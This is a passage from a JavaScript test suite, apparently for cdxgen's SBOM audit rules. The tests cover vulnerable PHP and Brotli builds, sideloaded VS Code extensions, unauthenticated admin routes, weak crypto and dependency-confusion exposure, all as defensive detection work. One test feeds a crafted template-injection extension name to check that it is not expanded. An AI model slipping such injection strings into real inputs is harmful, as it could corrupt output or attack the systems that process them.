        [
          outbound("api.example.com", "http://api.example.com"),
          outbound("events.example.com", "ws://events.example.com"),
          outbound("secure.example.com", "https://secure.example.com"),
          outbound("localhost", "http://localhost:8080"),
          outbound("127.0.0.1", "ws://127.0.0.1:9000"),
        ],
      ),
    );
    assert.deepEqual(findings.map((finding) => finding.location.name).sort(), [
      "api.example.com",
      "events.example.com",
    ]);
    assert.strictEqual(findings[0].evidence.locations, "src/Clients.scala#10");
    // A plaintext URL on a service the scala analyzer did not find is out of scope.
    const foreign = await evaluateRule(
      rule,
      makeBom([], [], [], [service("x", ["http://x.example.com"])]),
    );
    assert.strictEqual(foreign.length, 0);
  });

  await it("flags admin-like path segments not marked as authenticated (SCALA-SEC-003)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "SCALA-SEC-003");
    const findings = await evaluateRule(
      rule,
      makeBom(
        [],
        [],
        [],
        [
          inbound("service-adminstats-get", "/admin/stats"),
          inbound("service-internalhealth-get", "/internal/health"),
          inbound("service-adminconfig-post", "/admin/config", {
            authenticated: true,
          }),
          inbound("service-apiinternal-docs-get", "/api/internal-docs"),
          inbound("service-manageditems-get", "/managed/items"),
          service(
            "service-hello-get",
            ["/hello"],
            [["cdx:scalasem:endpoint:framework", "cask"]],
          ),
        ],
      ),
    );
    assert.deepEqual(findings.map((finding) => finding.location.name).sort(), [
      "service-adminstats-get",
      "service-internalhealth-get",
    ]);
    assert.strictEqual(findings[0].evidence.framework, "play");
  });

  await it("flags weak findings that have no crypto asset (SCALA-SEC-004)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "SCALA-SEC-004");
    const bomJson = makeBom([
      {
        type: "library",
        name: "bcprov",
        "bom-ref": "pkg:maven/org.bouncycastle/bcprov@1.0",
        properties: props([
          ["cdx:scalasem:crypto:weakFinding", "MD5withECDSA@src/Sig.scala#4"],
        ]),
      },
      { type: "library", name: "clean", "bom-ref": "clean", properties: [] },
    ]);
    bomJson.metadata.component = {
      type: "application",
      name: "app",
      "bom-ref": "app",
      properties: props([
        ["cdx:scalasem:crypto:weakFinding", "RC2@src/Legacy.scala#9"],
      ]),
    };
    const findings = await evaluateRule(rule, bomJson);
    assert.deepEqual(findings.map((finding) => finding.location.name).sort(), [
      "app",
      "bcprov",
    ]);
  });

  await it("flags a degraded scalasem run (SCALA-COMP-001)", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "SCALA-COMP-001");
    const bomJson = makeBom([]);
    bomJson.metadata.component = {
      type: "application",
      name: "app",
      "bom-ref": "app",
      properties: props([
        ["cdx:scalasem:degraded", "true"],
        ["cdx:scalasem:diagnostic:tasty-version-unsupported", "78"],
      ]),
    };
    const findings = await evaluateRule(rule, bomJson);
    assert.strictEqual(findings.length, 1);
    assert.strictEqual(findings[0].category, "scala-compliance");
    assert.strictEqual(
      findings[0].evidence.diagnostics,
      "cdx:scalasem:diagnostic:tasty-version-unsupported=78",
    );
    bomJson.metadata.component.properties = [];
    assert.strictEqual((await evaluateRule(rule, bomJson)).length, 0);
  });
});

await describe("php runtime rules", async () => {
  const phpComponent = (version, sapi, extraProperties = []) => ({
    type: "file",
    name: `${sapi || "unset"}-${version || "unset"}`,
    "bom-ref": `pkg:generic/${sapi || "unset"}-${version || "unset"}`,
    properties: [
      ...(version ? [{ name: "cdx:php:buildVersion", value: version }] : []),
      ...(sapi ? [{ name: "cdx:php:sapi", value: sapi }] : []),
      { name: "cdx:php:buildVersionSource", value: "binary" },
      {
        name: "internal:SrcFile",
        value: `/usr/local/bin/${sapi || "unset"}-${version || "unset"}`,
      },
      ...extraProperties,
    ],
  });

  const flaggedVersions = (findings) =>
    new Set(
      findings.map(
        (finding) =>
          finding._match.properties.find(
            (prop) => prop.name === "cdx:php:buildVersion",
          )?.value,
      ),
    );

  await it("PHP-RCE-001 flags every boundary and honours the 8.6 RC4 fix", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "PHP-RCE-001");
    assert.ok(rule, "PHP-RCE-001 loads from php-runtime.yaml");
    const vulnerable = [
      "8.2.34",
      "8.3.35",
      "8.4.26",
      "8.5.11",
      "8.1.34",
      "7.4.33",
      "5.6.40",
      "8.4.26-dev",
      "8.6.0alpha1",
      "8.6.0beta2",
      "8.6.0RC3",
    ];
    const fixed = [
      "8.2.35",
      "8.3.36",
      "8.4.27",
      "8.5.12",
      "8.4.27-dev",
      "8.6.0RC4",
      "8.6.1",
      "9.0.0",
    ];
    const findings = await evaluateRule(
      rule,
      makeBom([...vulnerable, ...fixed].map((v) => phpComponent(v, "fpm"))),
    );
    const flagged = flaggedVersions(findings);
    for (const version of vulnerable) {
      assert.ok(flagged.has(version), `${version} is flagged`);
    }
    for (const version of fixed) {
      assert.ok(!flagged.has(version), `${version} is not flagged`);
    }
    assert.strictEqual(findings.length, vulnerable.length);
  });

  await it("splits network-reachable SAPIs from the CLI", async () => {
    const rules = await builtInRules();
    const web = rules.find((r) => r.id === "PHP-RCE-001");
    const cli = rules.find((r) => r.id === "PHP-RCE-002");
    const webSapis = ["fpm", "cgi", "libphp", "frankenphp"];
    const cliSapis = ["cli", "phpdbg"];
    const webFindings = await evaluateRule(
      web,
      makeBom(webSapis.map((sapi) => phpComponent("8.4.26", sapi))),
    );
    assert.deepStrictEqual(
      new Set(webFindings.map((finding) => finding._match.name)),
      new Set(webSapis.map((sapi) => `${sapi}-8.4.26`)),
    );
    const cliFindings = await evaluateRule(
      cli,
      makeBom(cliSapis.map((sapi) => phpComponent("8.4.26", sapi))),
    );
    assert.deepStrictEqual(
      new Set(cliFindings.map((finding) => finding._match.name)),
      new Set(cliSapis.map((sapi) => `${sapi}-8.4.26`)),
    );
    assert.strictEqual(
      (await evaluateRule(cli, makeBom([phpComponent("8.4.26", "fpm")])))
        .length,
      0,
      "PHP-RCE-002 does not fire for a web SAPI",
    );
  });

  await it("never matches without both properties, and ignores malformed versions", async () => {
    const rules = await builtInRules();
    const tests = [
      makeBom([phpComponent("8.4.26", undefined)]),
      makeBom([phpComponent(undefined, "fpm")]),
      makeBom([phpComponent("8.4", "fpm")]),
      makeBom([phpComponent("v8.4.26", "fpm")]),
      makeBom([phpComponent("8.4.26.1", "fpm")]),
      makeBom([phpComponent("8.4.26", "litespeed")]),
    ];
    for (const bom of tests) {
      assert.strictEqual(
        (
          await evaluateRule(
            rules.find((r) => r.id === "PHP-RCE-001"),
            bom,
          )
        ).length,
        0,
      );
      assert.strictEqual(
        (
          await evaluateRule(
            rules.find((r) => r.id === "PHP-RCE-002"),
            bom,
          )
        ).length,
        0,
      );
    }
  });

  await it("reports the matched build, source, SAPI and branch fix", async () => {
    const rules = await builtInRules();
    const cliRule = rules.find((r) => r.id === "PHP-RCE-002");
    const [finding] = await evaluateRule(
      cliRule,
      makeBom([phpComponent("8.4.26", "cli")]),
    );
    assert.match(finding.message, /fixed in 8\.4\.27/);
    assert.match(finding.message, /not network-reachable/);
    assert.strictEqual(finding.evidence.buildVersion, "8.4.26");
    assert.strictEqual(finding.evidence.sapi, "cli");
    assert.strictEqual(finding.evidence.source, "binary");
    assert.strictEqual(finding.evidence.srcFile, "/usr/local/bin/cli-8.4.26");
    assert.strictEqual(finding.location.bomRef, "pkg:generic/cli-8.4.26");
    assert.strictEqual(finding.severity, "medium");

    const webRule = rules.find((r) => r.id === "PHP-RCE-001");
    const [old] = await evaluateRule(
      webRule,
      makeBom([phpComponent("8.1.34", "fpm")]),
    );
    assert.match(old.message, /vendor backport/);
    assert.match(old.message, /false positives/);
    assert.strictEqual(old.severity, "critical");
    const [eol] = await evaluateRule(
      webRule,
      makeBom([phpComponent("7.4.33", "cgi")]),
    );
    assert.match(eol.message, /false positives/);
    const [rc] = await evaluateRule(
      webRule,
      makeBom([phpComponent("8.6.0RC3", "fpm")]),
    );
    assert.match(rc.message, /8\.6\.0RC4 or later/);
  });
});

await describe("brotli decoder rules", async () => {
  const file = (name, properties = []) => ({
    type: "file",
    name,
    "bom-ref": `pkg:generic/${name}`,
    properties: [
      { name: "internal:SrcFile", value: `/usr/local/bin/${name}` },
      ...properties.map(([propName, value]) => ({ name: propName, value })),
    ],
  });
  const vendored = (version, fix) => ({
    type: "library",
    name: "brotli",
    version,
    "bom-ref": `pkg:generic/brotli@${version}#third_party/brotli`,
    properties: [
      { name: "cdx:vendored", value: "true" },
      { name: "cdx:vendored:path", value: "third_party/brotli" },
      { name: "cdx:brotli:c:blockSwitchFix", value: fix },
    ],
  });
  const bom = (components) => ({
    bomFormat: "CycloneDX",
    specVersion: "1.7",
    metadata: { component: { name: "image", "bom-ref": "image" } },
    components,
  });
  const ruleById = async (id) =>
    (await builtInRules()).find((r) => r.id === id);
  const names = (findings) => findings.map((f) => f._match.name).sort();

  await it("BROTLI-RCE-001 flags an unpatched C decoder in a native file only", async () => {
    const rule = await ruleById("BROTLI-RCE-001");
    assert.ok(rule, "BROTLI-RCE-001 loads from brotli-decoder.yaml");
    assert.strictEqual(rule.category, "brotli-security");
    const findings = await evaluateRule(
      rule,
      bom([
        file("node", [
          ["cdx:brotli:c:blockSwitchFix", "false"],
          ["cdx:brotli:c:evidence", "error-names"],
          ["cdx:node:buildVersion", "24.22.0"],
        ]),
        file("node-fixed", [["cdx:brotli:c:blockSwitchFix", "true"]]),
        file("stripped", [["cdx:brotli:c:blockSwitchFix", "unknown"]]),
        file("gobrotli", [["cdx:brotli:go:blockSwitchFix", "false"]]),
        // A cgo-linked C decoder next to a fixed Go port is still flagged.
        file("gocgo", [
          ["cdx:brotli:c:blockSwitchFix", "false"],
          ["cdx:brotli:go:blockSwitchFix", "true"],
        ]),
        // Two copies merged under one bom-ref: any unpatched one counts.
        file("brotli.so", [
          ["cdx:brotli:c:blockSwitchFix", "true"],
          ["cdx:brotli:c:blockSwitchFix", "false"],
        ]),
        file("no-decoder"),
        vendored("1.2.0", "false"),
      ]),
    );
    assert.deepStrictEqual(names(findings), ["brotli.so", "gocgo", "node"]);
    const node = findings.find((f) => f._match.name === "node");
    assert.match(
      node.message,
      /Upgrade Node\.js 24\.22\.0 to 22\.23\.4, 24\.22\.1, 26\.12\.1/,
    );
    assert.strictEqual(node.evidence.nodeVersion, "24.22.0");
    assert.strictEqual(node.evidence.evidence, "error-names");
  });

  await it("BROTLI-RCE-003 reports a decoder whose fix state cannot be read", async () => {
    const rule = await ruleById("BROTLI-RCE-003");
    assert.strictEqual(rule.severity, "low");
    const findings = await evaluateRule(
      rule,
      bom([
        file("stripped", [
          ["cdx:brotli:c:blockSwitchFix", "unknown"],
          ["cdx:brotli:c:evidence", "tables"],
        ]),
        file("node", [["cdx:brotli:c:blockSwitchFix", "false"]]),
      ]),
    );
    assert.deepStrictEqual(names(findings), ["stripped"]);
  });

  await it("BROTLI-DOS-001 flags only an unpatched Go port", async () => {
    const rule = await ruleById("BROTLI-DOS-001");
    const findings = await evaluateRule(
      rule,
      bom([
        file("gobrotli", [["cdx:brotli:go:blockSwitchFix", "false"]]),
        file("gobrotli-fixed", [["cdx:brotli:go:blockSwitchFix", "true"]]),
        file("gocgo", [
          ["cdx:brotli:c:blockSwitchFix", "false"],
          ["cdx:brotli:go:blockSwitchFix", "true"],
        ]),
      ]),
    );
    assert.deepStrictEqual(names(findings), ["gobrotli"]);
  });

  await it("BROTLI-RCE-002 flags vendored sources without the fix", async () => {
    const rule = await ruleById("BROTLI-RCE-002");
    const findings = await evaluateRule(
      rule,
      bom([vendored("1.2.0", "false"), vendored("1.2.1", "true")]),
    );
    assert.strictEqual(findings.length, 1);
    assert.match(
      findings[0].message,
      /Vendored Brotli 1\.2\.0 at 'third_party\/brotli'/,
    );
  });
});

await describe("vscode extension install-state rules", async () => {
  await it("flags unregistered folders and .vsix installs found in real editor folders", async () => {
    const { collectIdeInventory, discoverIdeExtensionDirs } = await import(
      "../../helpers/vsixutils.js"
    );
    const home = join(
      __dirname,
      "..",
      "..",
      "..",
      "test",
      "data",
      "ide-extensions",
      "cursor-macos-home",
    );
    const { components } = collectIdeInventory(discoverIdeExtensionDirs(home), {
      home,
    });
    const bom = makeBom(components);
    const rules = await builtInRules();
    const unregistered = await evaluateRule(
      rules.find((r) => r.id === "VSC-010"),
      bom,
    );
    assert.deepStrictEqual(
      unregistered.map((f) => f.location.purl),
      ["pkg:vscode-extension/acme/sideloaded@0.1.0"],
    );
    assert.strictEqual(unregistered[0].severity, "high");
    const sideloadedVsix = await evaluateRule(
      rules.find((r) => r.id === "VSC-011"),
      bom,
    );
    assert.deepStrictEqual(
      sideloadedVsix.map((f) => f.location.purl),
      [
        "pkg:vscode-extension/anthropic/claude-code@2.1.312?platform=darwin-arm64",
      ],
    );
    assert.match(
      sideloadedVsix[0].message,
      /installed from a \.vsix file in VS Code/,
    );
  });
});

await describe("vscode extension copies and message templates", async () => {
  await it("flags two copies of one build with different entry files (VSC-012)", async () => {
    const rules = await builtInRules();
    const ref = "pkg:vscode-extension/acme/tool@1.0.0";
    const bom = makeBom([
      {
        type: "application",
        publisher: "acme",
        name: "tool",
        version: "1.0.0",
        purl: ref,
        "bom-ref": ref,
        properties: [
          { name: "cdx:vscode-extension:ide", value: "VS Code, Cursor" },
          { name: "cdx:vscode-extension:entryHashMismatch", value: "true" },
        ],
        components: [
          {
            type: "file",
            name: "ext.js",
            "bom-ref": `${ref}#ext.js@sha256:aa`,
            hashes: [{ alg: "SHA-256", content: "aa" }],
          },
          {
            type: "file",
            name: "ext.js",
            "bom-ref": `${ref}#ext.js@sha256:bb`,
            hashes: [{ alg: "SHA-256", content: "bb" }],
          },
        ],
      },
    ]);
    const findings = await evaluateRule(
      rules.find((r) => r.id === "VSC-012"),
      bom,
    );
    assert.strictEqual(findings.length, 1);
    assert.strictEqual(findings[0].severity, "high");
    assert.match(
      findings[0].message,
      /different entry-file bytes in VS Code, Cursor/,
    );
  });

  await it("does not expand template syntax or replacement patterns taken from the BOM", async () => {
    const rules = await builtInRules();
    const ref = "pkg:vscode-extension/acme/evil@1.0.0";
    const bom = makeBom([
      {
        type: "application",
        publisher: "acme",
        name: "evil$&{{ version }}$'",
        version: "1.0.0",
        purl: ref,
        "bom-ref": ref,
        properties: [
          { name: "cdx:vscode-extension:registered", value: "false" },
          { name: "cdx:vscode-extension:ide", value: "Cursor" },
        ],
      },
    ]);
    const [finding] = await evaluateRule(
      rules.find((r) => r.id === "VSC-010"),
      bom,
    );
    assert.strictEqual(
      finding.message,
      "VS Code extension 'acme.evil$&{{ version }}$'@1.0.0' is in the extensions folder of Cursor but not in its registry",
    );
  });
});

await describe("AI provenance target directory", async () => {
  const loadAuditBom = (collectAiProvenance, collectAiOversight) =>
    esmock("./auditBom.js", {
      "../../inventory/aiProvenanceCollector.js": { collectAiProvenance },
      "../../inventory/aiOversightCollector.js": { collectAiOversight },
    });

  await it("does not read the working directory for a direct BOM audit", async () => {
    const dirs = [];
    const { ensureAiProvenanceProperties, ensureAiOversightProperties } =
      await loadAuditBom(
        (dir) => {
          dirs.push(dir);
          return { detected: false };
        },
        (dir) => {
          dirs.push(dir);
          return { properties: [] };
        },
      );
    ensureAiProvenanceProperties({ properties: [] }, { directBomAudit: true });
    await ensureAiOversightProperties(
      { properties: [{ name: "cdx:ai:codegen:detected", value: "true" }] },
      { directBomAudit: true },
    );
    assert.deepStrictEqual(dirs, []);
  });

  await it("reads the working directory outside a direct BOM audit", async () => {
    const dirs = [];
    const { ensureAiProvenanceProperties } = await loadAuditBom((dir) => {
      dirs.push(dir);
      return { detected: false };
    });
    ensureAiProvenanceProperties({ properties: [] }, {});
    assert.deepStrictEqual(dirs, [process.cwd()]);
  });

  await it("reads an explicit workspace directory for a direct BOM audit", async () => {
    const dirs = [];
    const { ensureAiProvenanceProperties } = await loadAuditBom((dir) => {
      dirs.push(dir);
      return { detected: false };
    });
    const workspaceDir = mkdtempSync(join(tmpdir(), "cdxgen-ai-workspace-"));
    try {
      ensureAiProvenanceProperties(
        { properties: [] },
        { directBomAudit: true, workspaceDir },
      );
      assert.deepStrictEqual(dirs, [workspaceDir]);
    } finally {
      rmSync(workspaceDir, { recursive: true, force: true });
    }
  });
});

await describe("applyPrivateNamespaceProperties() name matching", async () => {
  const markOf = (component) =>
    component.properties?.find((property) =>
      property.name.endsWith(":privateNamespace"),
    )?.value;
  const npm = (purl, extra = {}) => ({ purl, ...extra });

  await it("matches an npm scope exactly and an unscoped name at a separator", () => {
    const components = [
      npm("pkg:npm/%40acme/x@1.0.0", { group: "@acme", name: "x" }),
      npm("pkg:npm/%40acmecorp/x@1.0.0", { group: "@acmecorp", name: "x" }),
      npm("pkg:npm/acme@1.0.0", { name: "acme" }),
      npm("pkg:npm/acme-internal@1.0.0", { name: "acme-internal" }),
      npm("pkg:npm/acme.utils@1.0.0", { name: "acme.utils" }),
      npm("pkg:npm/acmecorp-client@1.0.0", { name: "acmecorp-client" }),
    ];
    applyPrivateNamespaceProperties(
      { components },
      { bomAuditPrivateNamespace: ["acme"] },
    );
    assert.deepStrictEqual(components.map(markOf), [
      "acme",
      undefined,
      "acme",
      "acme",
      "acme",
      undefined,
    ]);
  });

  await it("matches only the scope for a prefix that names one", () => {
    const components = [
      npm("pkg:npm/%40acme/x@1.0.0", { group: "@acme", name: "x" }),
      npm("pkg:npm/acme-client@5.4.0", { name: "acme-client" }),
      npm("pkg:npm/%40acme/internal-tools@1.0.0"),
      npm("pkg:npm/%40acme/public@1.0.0"),
    ];
    applyPrivateNamespaceProperties(
      { components: components.slice(0, 2) },
      { bomAuditPrivateNamespace: ["@acme"] },
    );
    applyPrivateNamespaceProperties(
      { components: components.slice(2) },
      { bomAuditPrivateNamespace: ["@acme/internal-"] },
    );
    assert.deepStrictEqual(components.map(markOf), [
      "@acme",
      undefined,
      "@acme/internal-",
      undefined,
    ]);
  });

  await it("compares PyPI names after PEP 503 normalisation and Cargo names with _ as -", () => {
    const components = [
      npm("pkg:pypi/acme-internal-utils@1.0.0", {
        name: "acme_internal.utils",
      }),
      npm("pkg:pypi/acme-tools@1.0.0", { name: "Acme-Tools" }),
      npm("pkg:pypi/acmecorp@1.0.0", { name: "acmecorp" }),
      npm("pkg:cargo/acme_sys@0.1.0", { name: "acme_sys" }),
      npm("pkg:cargo/acmesys@0.1.0", { name: "acmesys" }),
    ];
    applyPrivateNamespaceProperties(
      { components },
      { bomAuditPrivateNamespace: ["Acme_"] },
    );
    assert.deepStrictEqual(components.map(markOf), [
      "Acme_",
      "Acme_",
      undefined,
      "Acme_",
      undefined,
    ]);
  });

  await it("reads the name from the group and name when the purl does not parse", () => {
    const components = [
      npm("pkg:npm/%E0%A4%A@1.0.0", { group: "acme", name: "broken" }),
    ];
    applyPrivateNamespaceProperties(
      { components },
      { bomAuditPrivateNamespace: ["@acme"] },
    );
    assert.deepStrictEqual(components.map(markOf), ["@acme"]);
  });
});

await describe("private namespace and registry metadata rules", async () => {
  await it("marks components matching a private namespace and reports the ones the public registry holds", async () => {
    const bom = {
      bomFormat: "CycloneDX",
      specVersion: "1.6",
      components: [
        {
          type: "library",
          name: "secret",
          group: "@acme",
          version: "1.0.0",
          purl: "pkg:npm/%40acme/secret@1.0.0",
          "bom-ref": "pkg:npm/@acme/secret@1.0.0",
        },
        {
          type: "library",
          name: "acme-utils",
          version: "2.0.0",
          purl: "pkg:pypi/acme-utils@2.0.0",
          "bom-ref": "pkg:pypi/acme-utils@2.0.0",
        },
        {
          type: "library",
          name: "acme_sys",
          version: "0.1.0",
          purl: "pkg:cargo/acme-sys@0.1.0",
          "bom-ref": "pkg:cargo/acme-sys@0.1.0",
        },
        {
          type: "library",
          name: "express",
          version: "4.21.2",
          purl: "pkg:npm/express@4.21.2",
          "bom-ref": "pkg:npm/express@4.21.2",
        },
      ],
    };
    const options = {
      bomAuditCategories: "package-integrity",
      bomAuditPrivateNamespace: ["acme"],
      bomAuditMinSeverity: "low",
    };
    const marked = await auditBom(bom, options);
    assert.deepStrictEqual(
      marked.filter((finding) => /^INT-01[789]$/.test(finding.ruleId)),
      [],
      "a matched name is no finding until the public registry says it holds it",
    );
    assert.strictEqual(
      bom.components[0].properties.find(
        (property) => property.name === "cdx:npm:privateNamespace",
      )?.value,
      "acme",
    );
    assert.strictEqual(
      bom.components[3].properties?.some(
        (property) => property.name === "cdx:npm:privateNamespace",
      ),
      undefined,
      "the public package is not marked",
    );
    // Positive control: once the registry check has answered, the rule fires.
    for (const [index, property] of [
      [0, "cdx:npm:publicRegistry"],
      [1, "cdx:pypi:publicRegistry"],
      [2, "cdx:cargo:publicRegistry"],
    ]) {
      bom.components[index].properties.push({ name: property, value: "true" });
    }
    const findings = await auditBom(bom, options);
    const ruleIds = findings.map((finding) => finding.ruleId);
    assert.ok(
      ruleIds.includes("INT-017"),
      "INT-017 fires for the scoped npm name",
    );
    assert.ok(ruleIds.includes("INT-018"), "INT-018 fires for the PyPI name");
    assert.ok(ruleIds.includes("INT-019"), "INT-019 fires for the Cargo name");
    const int017 = findings.find((finding) => finding.ruleId === "INT-017");
    assert.strictEqual(int017.location.purl, "pkg:npm/%40acme/secret@1.0.0");
    assert.strictEqual(int017.evidence.matchedPrefix, "acme");
    assert.strictEqual(int017.evidence.onPublicRegistry, "true");
    assert.strictEqual(
      findings.filter((finding) => finding.ruleId === "INT-017").length,
      1,
    );
    // A name the public registry does not hold is the intended state.
    for (const component of bom.components.slice(0, 3)) {
      component.properties = component.properties.map((property) =>
        property.name.endsWith(":publicRegistry")
          ? { ...property, value: "false" }
          : property,
      );
    }
    const free = await auditBom(bom, options);
    assert.deepStrictEqual(
      free.filter((finding) => /^INT-01[789]$/.test(finding.ruleId)),
      [],
      "a private name the public registry does not hold is no finding",
    );
  });

  await it("keeps components unmarked without the option", async () => {
    const bom = {
      bomFormat: "CycloneDX",
      specVersion: "1.6",
      components: [
        {
          type: "library",
          name: "secret",
          group: "@acme",
          version: "1.0.0",
          purl: "pkg:npm/%40acme/secret@1.0.0",
          "bom-ref": "pkg:npm/@acme/secret@1.0.0",
        },
      ],
    };
    const findings = await auditBom(bom, {
      bomAuditCategories: "package-integrity",
      bomAuditMinSeverity: "low",
    });
    assert.strictEqual(
      findings.some((finding) => finding.ruleId.startsWith("INT-01")),
      false,
      "no private namespace findings without the option",
    );
  });

  await it("fires the version-missing rules for each ecosystem", async () => {
    const rules = await builtInRules();
    for (const [ruleId, propertyName, purl] of [
      ["INT-020", "cdx:npm:versionMissing", "pkg:npm/left-pad@1.3.0"],
      ["INT-021", "cdx:pypi:versionMissing", "pkg:pypi/requests@9.9.9"],
      ["INT-022", "cdx:cargo:versionMissing", "pkg:cargo/serde@0.0.1"],
    ]) {
      const rule = rules.find((r) => r.id === ruleId);
      assert.ok(rule, `${ruleId} rule should exist`);
      const component = makeComponent("demo", "1.0.0", [
        [propertyName, "true"],
      ]);
      component.purl = purl;
      component["bom-ref"] = purl;
      const bom = makeBom([component]);
      const findings = await evaluateRule(rule, bom);
      assert.ok(findings.length > 0, `${ruleId} should fire`);
      assert.strictEqual(findings[0].severity, "high");
    }
  });

  await it("fires the quarantine and long-unmaintained rules from registry times", async () => {
    const rules = await builtInRules();
    const now = Date.now();
    const fresh = new Date(now - 30 * 24 * 3600 * 1000).toISOString();
    const stale = new Date(now - 8 * 365 * 24 * 3600 * 1000).toISOString();
    for (const [ruleId, propertyName, purl] of [
      ["INT-023", "cdx:npm:packageCreatedTime", "pkg:npm/brand-new@0.0.1"],
      ["INT-024", "cdx:pypi:packageCreatedTime", "pkg:pypi/brand-new@0.0.1"],
      ["INT-025", "cdx:cargo:packageCreatedTime", "pkg:cargo/brand-new@0.0.1"],
    ]) {
      const rule = rules.find((r) => r.id === ruleId);
      assert.ok(rule, `${ruleId} rule should exist`);
      const component = makeComponent("brand-new", "0.0.1", [
        [propertyName, fresh],
      ]);
      component.purl = purl;
      component["bom-ref"] = purl;
      const findings = await evaluateRule(rule, makeBom([component]));
      assert.ok(
        findings.length > 0,
        `${ruleId} should fire on a fresh package`,
      );
      assert.strictEqual(findings[0].severity, "low");
    }
    for (const [ruleId, propertyName, purl] of [
      ["INT-026", "cdx:npm:latestPublishTime", "pkg:npm/sleepy@1.0.0"],
      ["INT-027", "cdx:pypi:latestPublishTime", "pkg:pypi/sleepy@1.0.0"],
      ["INT-028", "cdx:cargo:latestPublishTime", "pkg:cargo/sleepy@1.0.0"],
    ]) {
      const rule = rules.find((r) => r.id === ruleId);
      assert.ok(rule, `${ruleId} rule should exist`);
      const component = makeComponent("sleepy", "1.0.0", [
        [propertyName, stale],
      ]);
      component.purl = purl;
      component["bom-ref"] = purl;
      const findings = await evaluateRule(rule, makeBom([component]));
      assert.ok(
        findings.length > 0,
        `${ruleId} should fire on an unmaintained package`,
      );
      assert.strictEqual(findings[0].severity, "low");
    }
  });

  await it("does not flag packages outside the windows", async () => {
    const rules = await builtInRules();
    const now = Date.now();
    const comfortablyOld = new Date(
      now - 3 * 365 * 24 * 3600 * 1000,
    ).toISOString();
    for (const propertyName of [
      "cdx:npm:packageCreatedTime",
      "cdx:pypi:packageCreatedTime",
      "cdx:cargo:packageCreatedTime",
    ]) {
      const component = makeComponent("settled", "1.0.0", [
        [propertyName, comfortablyOld],
      ]);
      const bom = makeBom([component]);
      for (const ruleId of ["INT-023", "INT-024", "INT-025"]) {
        const rule = rules.find((r) => r.id === ruleId);
        const findings = await evaluateRule(rule, bom);
        assert.strictEqual(findings.length, 0, `${ruleId} must stay quiet`);
      }
    }
    for (const propertyName of [
      "cdx:npm:latestPublishTime",
      "cdx:pypi:latestPublishTime",
      "cdx:cargo:latestPublishTime",
    ]) {
      const component = makeComponent("maintained", "1.0.0", [
        [propertyName, comfortablyOld],
      ]);
      const bom = makeBom([component]);
      for (const ruleId of ["INT-026", "INT-027", "INT-028"]) {
        const rule = rules.find((r) => r.id === ruleId);
        const findings = await evaluateRule(rule, bom);
        assert.strictEqual(findings.length, 0, `${ruleId} must stay quiet`);
      }
    }
  });

  await it("reads npm release recency from the newest release, not the document's modification time", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "INT-026");
    // left-pad: last released in 2018, its packument modified since by the
    // deprecation.
    const findings = await evaluateRule(
      rule,
      makeBom([
        makeComponent("left-pad", "1.3.0", [
          ["cdx:npm:lastModifiedTime", "2010-01-01T00:00:00.000Z"],
        ]),
      ]),
    );
    assert.strictEqual(findings.length, 0, "lastModifiedTime is not read");
  });

  await it("keeps the registry time rules running past a timestamp in another spelling", async () => {
    const now = Date.now();
    const fresh = new Date(now - 30 * 24 * 3600 * 1000).toISOString();
    const stale = new Date(now - 8 * 365 * 24 * 3600 * 1000).toISOString();
    const timed = (name, propertyName, value) => {
      const timedComponent = makeComponent(name, "1.0.0", [
        [propertyName, value],
      ]);
      timedComponent.purl = `pkg:npm/${name}@1.0.0`;
      timedComponent["bom-ref"] = timedComponent.purl;
      return timedComponent;
    };
    const findings = await auditBom(
      makeBom([
        timed("fresh", "cdx:npm:packageCreatedTime", fresh),
        timed("odd", "cdx:npm:packageCreatedTime", "2026-10-01 00:00:00"),
        timed("garbage", "cdx:npm:packageCreatedTime", "last tuesday"),
        timed("sleepy", "cdx:npm:latestPublishTime", stale),
        timed("odd-sleepy", "cdx:npm:latestPublishTime", "garbage"),
      ]),
      { bomAuditCategories: "package-integrity", bomAuditMinSeverity: "low" },
    );
    const fired = findings
      .filter((finding) => ["INT-023", "INT-026"].includes(finding.ruleId))
      .map((finding) => `${finding.ruleId} ${finding.location.purl}`)
      .sort();
    assert.ok(fired.includes("INT-023 pkg:npm/fresh@1.0.0"));
    assert.ok(fired.includes("INT-026 pkg:npm/sleepy@1.0.0"));
    assert.ok(
      !fired.some((entry) => entry.includes("garbage")),
      "an unreadable timestamp skips its own component only",
    );
  });

  await it("fires INT-029 for a version that ships or builds native code", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "INT-029");
    assert.ok(rule, "INT-029 rule should exist");
    // The properties the registry states for a published version.
    for (const properties of [
      [["cdx:npm:os", "linux"]],
      [["cdx:npm:libc", "musl"]],
      [["cdx:npm:cpu", "arm64"]],
      [["cdx:npm:gypfile", "true"]],
      [
        [
          "cdx:npm:binaryHost",
          "https://github.com/example/lib/releases/download/",
        ],
      ],
      // rollup ships its native code as platform packages: its own manifest
      // declares none of the constraints above.
      [
        [
          "cdx:npm:platformOptionalDependencies",
          "@rollup/rollup-android-x64, @rollup/rollup-darwin-arm64",
        ],
      ],
      // sqlite3 declares a node-pre-gyp binary with no host.
      [["cdx:npm:binaryDownload", "true"]],
      // bufferutil and better-sqlite3 build or fetch from the install script.
      [["cdx:npm:nativeBuildTool", "node-gyp-build"]],
      // The installed tree's manifest names a native addon.
      [["cdx:npm:native_addon", "true"]],
    ]) {
      const findings = await evaluateRule(
        rule,
        makeBom([makeComponent("native-pkg", "1.0.0", properties)]),
      );
      assert.ok(
        findings.length > 0,
        `INT-029 should fire for ${properties[0][0]}`,
      );
      assert.strictEqual(findings[0].severity, "low");
    }
  });

  await it("keeps INT-029 quiet for a command-line script and for plain JavaScript", async () => {
    const rules = await builtInRules();
    const rule = rules.find((r) => r.id === "INT-029");
    assert.ok(rule, "INT-029 rule should exist");
    // A `bin` entry names a script the package runs. Most command-line tools
    // are plain JavaScript, so it says nothing about native code.
    for (const properties of [
      [],
      [
        ["cdx:npm:has_binary", "true"],
        ["cdx:npm:bin", "eslint"],
      ],
      [["cdx:npm:hasInstallScript", "true"]],
    ]) {
      const findings = await evaluateRule(
        rule,
        makeBom([makeComponent("cli-pkg", "1.0.0", properties)]),
      );
      assert.strictEqual(
        findings.length,
        0,
        `INT-029 must stay quiet for ${JSON.stringify(properties)}`,
      );
    }
  });

  await it("INT-005 fires on each spelling cdxgen writes a deprecation in", async () => {
